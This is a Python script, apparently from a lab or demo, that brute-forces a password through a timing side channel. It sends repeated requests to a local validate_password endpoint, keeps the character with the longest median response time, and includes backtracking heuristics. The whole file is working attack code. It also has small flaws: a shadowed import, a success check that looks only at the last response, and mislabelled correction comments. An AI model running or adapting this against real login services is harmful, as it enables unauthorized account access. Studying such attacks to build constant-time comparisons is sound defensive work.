from os import times
import time
from numpy import median
import requests 
import random
import argparse
import statistics

URL = "http://127.0.0.1:5000/validate_password"


parser = argparse.ArgumentParser(description='Attacker app')
parser.add_argument('--iter', action="store", dest='iter', default=3)
args = parser.parse_args()

ITER = int(args.iter)
# var init
char_list = list('_abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()')
char_time_index = {char: [] for char in char_list}
validated_chars = ""
last_validated_char_number = 0
brutforce_password = ""
char_index = 0
run_median_time = 0
last_run_median_time = 0
all_runs_median_times = []


# we make a baseline for the time it takes to run the function with a wrong password
reference_time = []
for i in range(1,10):
    response = requests.post(URL, json={"user_input": "x" + "_" * 20})
    reference_time.append(response.elapsed.total_seconds())

median_reference_time = statistics.median(reference_time)
print("Median reference time: ", median_reference_time)


# main loop
while True:
    for i in range(0, ITER):
        for char_index in range(0, len(char_list)):
            brutforce_password = validated_chars + char_list[char_index] + "_" * (len(validated_chars) + 1)
            response = requests.post(URL, json={"user_input": brutforce_password})
            run_time = response.elapsed.total_seconds() - median_reference_time
            char_time_index[char_list[char_index]].append(run_time)

    char_medians = {
        char: statistics.median(times)
        for char, times in char_time_index.items()
    }
    selected_char_index = max(char_medians, key=char_medians.get)
    validated_chars += selected_char_index
    char_index += 1

    all_times = [t for times in char_time_index.values() for t in times]
    run_median_time = statistics.median(all_times)
    all_runs_median_times.append(run_median_time)
    selected_char_median = char_medians[selected_char_index]
    print(f"Median time for '{selected_char_index}': {selected_char_median:.6f}s")


    if response.text == "True":
        print("Password found:", validated_chars)
        break 
 
    print("Found so far: ", validated_chars)

    current_median = char_medians[selected_char_index]
    #init cond
    if last_run_median_time == 0:
        last_run_median_time = current_median
        char_time_index = {char: [] for char in char_list}
        continue  # Passe à la prochaine itération

    if current_median *1.2 < last_run_median_time:
        validated_chars = validated_chars[:-3]
        last_run_median_time = run_median_time = 0
        print(f"median time decreased, resetting to {validated_chars}")
        # soft correction
    elif current_median * 1.05 < last_run_median_time:
        validated_chars = validated_chars[:-2]
        last_run_median_time = run_median_time = 0
        print(f"median time did not increase, resetting to {validated_chars}") 
        # hard correction
    elif len(all_runs_median_times) > 6 and all_runs_median_times[-6] * 0.5 > current_median:
        validated_chars = ""
        print(f"median time decreased significantly, resetting.")
        all_runs_median_times = []
    else:
        last_run_median_time = current_median
        all_runs_median_times.append(current_median)
        char_time_index = {char: [] for char in char_list}
